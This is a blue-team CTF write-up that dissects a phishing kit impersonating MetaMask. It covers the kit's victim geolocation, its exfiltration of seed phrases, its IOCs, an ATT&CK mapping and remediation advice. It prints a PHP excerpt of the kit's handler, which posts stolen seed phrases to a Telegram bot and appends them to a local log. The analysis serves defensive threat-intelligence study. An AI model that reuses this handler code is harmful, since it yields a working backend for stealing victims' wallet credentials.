# GrabThePhisher - Phishing Kit Analysis & Threat Intel

**Environment:** CyberDefenders (Blue Team CTF) | **Category:** Threat Intelligence / Phishing Analysis | **Difficulty:** [add] | **Date completed:** [add your date, YYYY-MM-DD]
**Tags:** `threat-intelligence` `phishing` `static-analysis` `ioc-extraction` `attribution` `telegram` `mitre-attack`

> Educational lab exercise from CyberDefenders. Challenge-specific answer values (the Telegram bot token, chat ID, developer alias, and captured seed phrase) are redacted or masked in line with the platform's terms. The focus is the analysis approach and the intel extracted.

---

## Scenario & objective

A phishing kit recovered from a compromised server, built to impersonate a MetaMask (crypto wallet) flow and steal victims' seed phrases. The objective was to dissect the kit, work out how it captured and exfiltrated credentials, pull the indicators of compromise, and build a threat-intelligence picture of the operator.

This one needed no specialised tooling - the entire investigation was a static read of the kit's own source. That is the point worth drawing out: a single PHP file held the exfiltration logic, the attacker's infrastructure, and even an attribution breadcrumb.

## Approach & data sources

- **Evidence:** the phishing kit's files - principally `metamask.php` (the server-side handler) and `log.txt` (its local capture log)
- **Method:** static source-code review. No SIEM or forensic tool required; reading the handler revealed the full mechanism

## Investigation & findings

**The lure.** The kit presented a fake MetaMask page asking the victim to "restore" their wallet by entering their seed phrase - the master key to the wallet. The target wallet (MetaMask) and the kit's language (PHP) were both evident from the handler file `metamask.php`.

**The exfiltration mechanism.** Reading `metamask.php` exposed how a captured phrase was handled. The relevant logic, with answer values redacted:

```php
// metamask.php (excerpt - answer values redacted)
$request = file_get_contents("http://api.sypexgeo.net/json/".$_SERVER['REMOTE_ADDR']); // geolocate the victim by IP
...
$message = "<b>Wallet:</b> Metamask\n<b>Phrase:</b> ".$_POST["data"]."\n<b>IP:</b> ...";
sendTel($message);

function sendTel($message){
    $id    = "<redacted-chat-id>";
    $token = "<redacted-bot-token>";
    $url = "https://api.telegram.org/bot".$token."/sendMessage?chat_id=".$id."&text=".urlencode($message)."&parse_mode=html";
    file_get_contents($url);                                              // (1) real-time exfil to Telegram
    @file_put_contents($_SERVER['DOCUMENT_ROOT'].'/log/log.txt', $text, FILE_APPEND); // (2) local log fallback
}
```

Three things fall out of this:
- **Victim profiling:** the kit calls the **Sypex Geo** API to geolocate the victim by IP, enriching each stolen phrase with country/city.
- **Dual exfiltration (credential dumping):** every capture is sent in real time to a **Telegram bot** (via the Bot API, using a hardcoded token and chat ID) *and* appended locally to **`log.txt`** - redundancy so the attacker keeps the data even if the Telegram call fails.
- **Harvested so far:** `log.txt` held three captured seed phrases, meaning three victims had already been phished (the most recent entry being the latest victim).

**Attribution.** The handler carried a vanity comment block in which the kit's developer signed off with an alias (`<redacted-alias>`) - a genuine threat-intel breadcrumb that can be pivoted on to link this kit to other campaigns or forum activity.

## Questions addressed

The ten investigation questions worked through, with the four flag-type values masked in line with platform terms:

1. Wallet targeted for the seed phrase - **MetaMask**
2. File holding the phishing-kit code - **`metamask.php`**
3. Language the kit was written in - **PHP**
4. Service used to retrieve the victim's machine info - **Sypex Geo** (IP geolocation)
5. Seed phrases already collected - **three**
6. Seed phrase of the most recent incident - `<redacted>`
7. Medium(s) used for credential dumping - **local log (`log.txt`) + Telegram bot**
8. Telegram bot token - `<redacted>`
9. Chat ID of the phisher's channel - `<redacted>`
10. Alias of the kit developer - `<redacted>`

## Indicators of compromise (IOCs)

*Answer-specific values masked in line with platform terms.*

| Type | Indicator | Notes |
|---|---|---|
| File | `metamask.php` | Server-side handler running the phishing logic |
| File | `log.txt` | Local capture log (held three stolen seed phrases) |
| Service | `api.telegram.org` (bot `<redacted-token>`, chat `<redacted-id>`) | Real-time exfiltration channel |
| Service | `api.sypexgeo.net` | Victim IP geolocation |
| Actor | `<redacted-alias>` | Developer alias from the source comment |

## MITRE ATT&CK mapping

| Tactic | Technique | Observed as |
|---|---|---|
| Initial Access | T1566 - Phishing | Fake MetaMask "restore wallet" page |
| Credential Access | T1056.003 - Input Capture: Web Portal Capture | Seed-phrase form harvesting input |
| Collection | T1074 - Data Staged (Local) | Captures appended to `log.txt` |
| Exfiltration | T1567 - Exfiltration Over Web Service | Real-time send to the Telegram Bot API |

## Remediation & recommendations

- **Disrupt the infrastructure:** report the Telegram bot token/chat ID to Telegram for takedown, and request takedown of the hosting server.
- **Operationalise the IOCs:** push the kit's indicators (Telegram endpoint, hosting domain, file hashes) to block lists and threat-intel feeds; hunt for the same kit signatures elsewhere.
- **Detection:** alert on outbound traffic to `api.telegram.org` from web servers that have no business talking to it - a strong signal of this exfil pattern.
- **User awareness:** reinforce that a legitimate wallet never asks for a seed phrase on a web page; treat any such prompt as hostile.

## Lessons learned

- **Reading the attacker's own code is the fastest route to complete intel.** One PHP file gave up the capture logic, the exfil infrastructure, the victim count, and an attribution handle - no tooling required. Not every investigation needs a SIEM; sometimes the source is the evidence.
- **Attackers hide in legitimate services.** Telegram and a geolocation API are both normal services abused for exfil and profiling - which is exactly why detections should watch for *who* is calling them, not just block "known bad" hosts.
- **Always check for local artifacts.** The dual real-time-plus-local design means a responder who only watches the network would miss `log.txt` - the fuller evidence was on disk.
- **Ego is an IOC.** The developer's vanity alias in a code comment is a real pivot point for linking campaigns - threat actors routinely sign their work.
